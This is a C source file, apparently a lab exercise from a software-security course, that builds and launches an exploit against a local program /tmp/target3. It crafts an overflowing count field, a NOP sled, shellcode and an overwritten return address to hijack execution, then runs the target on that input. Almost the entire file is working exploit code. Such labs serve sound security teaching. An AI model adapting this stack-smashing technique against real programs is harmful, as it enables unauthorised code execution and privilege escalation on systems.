#include <string.h>
#include <unistd.h>
#include "shellcode.h"
#include "write_xploit.h"

#define TARGET "/tmp/target3"
#define DEFAULT_FILE "/tmp/xploit3_output"


int main(void)
{
  // This exploit will likely require more memory than fits on the stack
  size_t exploit_size = 25000;  // TODO determine exploit size
  char *exploit = malloc(exploit_size);

  // TODO fill exploit buffer
  unsigned long long ret = 0x7ffffffe8f48 + 100;
  int64_t count = -(int64_t) ((0ULL - 24000)/24);
  char str[50];
  sprintf(str, "%lu,", (u_int64_t)count);
  memcpy(exploit, str, strlen(str));
  memset(exploit + strlen(str), 0x90, 200);
  memcpy(exploit + strlen(str) + 200, shellcode, strlen(shellcode));
  memcpy(exploit + strlen(str) + 24008, &ret, 8);

  // Write xploit buffer to file
  write_xploit(exploit, exploit_size, DEFAULT_FILE);

  char *args[] = { TARGET, DEFAULT_FILE, NULL };
  char *env[] = { NULL };

  execve(TARGET, args, env);
  perror("execve failed");
  fprintf(stderr, "try running \"sudo make install\" in the targets directory\n");

  return 0;
}